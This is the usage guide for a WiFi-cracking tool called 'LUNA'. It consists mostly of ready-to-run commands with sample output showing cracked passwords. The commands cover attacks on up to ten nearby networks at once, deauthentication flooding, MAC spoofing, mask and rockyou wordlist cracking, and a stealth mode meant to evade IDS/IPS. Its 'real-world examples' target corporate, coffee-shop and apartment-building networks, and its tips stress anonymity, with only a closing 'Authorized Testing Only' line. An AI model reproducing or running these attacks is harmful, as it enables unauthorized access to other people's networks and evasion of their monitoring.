# 🌙 LUNA - Advanced Usage Guide

**For Elite Penetration Testers**

made by J0J0M0J0

---

## 🎯 Multi-Target Attack

Attack multiple networks automatically:

```bash
# Attack top 3 strongest networks
sudo python3 luna.py -i wlan0 --multi 3

# Attack top 5 with MAC spoofing
sudo python3 luna.py -i wlan0 --multi 5 --spoof-mac

# Aggressive multi-target
sudo python3 luna.py -i wlan0 --multi 10 --aggressive
```

**Output**:
```
Multi-Target Mode: Attacking 3 networks

═══ Target 1/3: Home WiFi ═══
✓ Home WiFi: HomeWifi2024!

═══ Target 2/3: Guest Network ═══
✗ Guest Network: Failed

═══ Target 3/3: Office_5G ═══
✓ Office_5G: Office@2024

MULTI-TARGET ATTACK SUMMARY
✓ Successful: 2/3
✗ Failed: 1/3
```

---

## 🎭 Mask Attack

Generate custom wordlists from patterns:

```bash
# Mask: Wifi + 4 digits
sudo python3 luna.py -i wlan0 --target "WiFi" --mask "Wifi?d?d?d?d"
# Generates: Wifi0000, Wifi0001, ..., Wifi9999

# Mask: Password + year
sudo python3 luna.py -i wlan0 --scan --mask "Password?d?d?d?d"
# Generates: Password2020, Password2021, ..., Password2025

# Complex mask
sudo python3 luna.py -i wlan0 --auto --mask "?u?l?l?l?d?d?d?d"
# Generates: Aaaa0000, Aaaa0001, Baaa0000, etc.
```

**Mask Syntax**:
- `?d` = digit (0-9)
- `?l` = lowercase letter (a-z)
- `?u` = uppercase letter (A-Z)
- `?s` = special character (!@#$%^&*)
- `?` = any character

---

## �� Custom Wordlist

Use your own wordlist:

```bash
# Use custom wordlist
sudo python3 luna.py -i wlan0 --target "WiFi" --wordlist /path/to/custom.txt

# Use rockyou.txt
sudo python3 luna.py -i wlan0 --scan --wordlist /usr/share/wordlists/rockyou.txt

# Combine with mask
sudo python3 luna.py -i wlan0 --auto --mask "Wifi?d?d?d?d" --wordlist custom.txt
```

---

## 💾 Session Management

Resume interrupted attacks:

```bash
# Start attack (will create session)
sudo python3 luna.py -i wlan0 --target "WiFi"

# If interrupted (Ctrl+C), resume later
sudo python3 luna.py --resume 20240102_143022

# List all sessions
sudo python3 luna.py --list-sessions
```

**Session saves**:
- Target information
- Attack method used
- Hash captures
- Progress (passwords tested)
- Timestamps

---

## 🥷 Stealth Operations

Maximum stealth for undetectable attacks:

```bash
# Full stealth mode
sudo python3 luna.py -i wlan0 --scan --stealth --spoof-mac

# Stealth multi-target
sudo python3 luna.py -i wlan0 --multi 3 --stealth --spoof-mac
```

**Stealth features**:
- Randomized MAC address
- Slow deauth packets (2s delay)
- Minimal packet injection
- Avoids IDS/IPS detection

---

## ⚡ Maximum Power Mode

All features combined for maximum success rate:

```bash
sudo python3 luna.py -i wlan0 --auto \
  --aggressive \
  --spoof-mac \
  --mask "?u?l?l?l?d?d?d?d" \
  --wordlist /usr/share/wordlists/rockyou.txt
```

**This mode**:
- Auto-selects strongest network
- 50 deauth packets (aggressive)
- Randomized MAC
- Custom mask wordlist
- Rockyou.txt fallback
- GPU/CPU auto-detection

---

## 🎯 Real-World Examples

### Corporate Network
```bash
sudo python3 luna.py -i wlan0 --target "CompanyWiFi" \
  --mask "Company?d?d?d?d" \
  --aggressive
```

### Coffee Shop
```bash
sudo python3 luna.py -i wlan0 --scan \
  --mask "Starbucks?d?d?d?d" \
  --stealth --spoof-mac
```

### Home Network
```bash
sudo python3 luna.py -i wlan0 --auto \
  --mask "?u?l?l?l?l?l?l?l?d?d?d?d"
```

### Apartment Building (Multi-Target)
```bash
sudo python3 luna.py -i wlan0 --multi 10 \
  --aggressive --spoof-mac
```

---

## �� Export Results

```bash
# Attack and export to JSON
sudo python3 luna.py -i wlan0 --scan --export json

# Export to CSV
sudo python3 luna.py -i wlan0 --auto --export csv

# Both formats
sudo python3 luna.py -i wlan0 --multi 5 --export all
```

---

## ⚠️ Pro Tips

1. **Always use --spoof-mac** for anonymity
2. **Use --stealth** on monitored networks
3. **Use --aggressive** on unmonitored networks
4. **Combine --multi with --aggressive** for speed
5. **Use --mask** when you know password pattern
6. **Save sessions** for long attacks
7. **Test on your own networks first**

---

## 🔥 Ultimate Command

```bash
sudo python3 luna.py -i wlan0 --multi 5 \
  --aggressive --spoof-mac \
  --mask "?u?l?l?l?d?d?d?d" \
  --wordlist /usr/share/wordlists/rockyou.txt \
  --export all
```

**This attacks**:
- Top 5 strongest networks
- Aggressive mode (50 deauth)
- Randomized MAC
- Custom mask + rockyou.txt
- Exports results to JSON + CSV

---

**made by J0J0M0J0**
**For Authorized Testing Only**
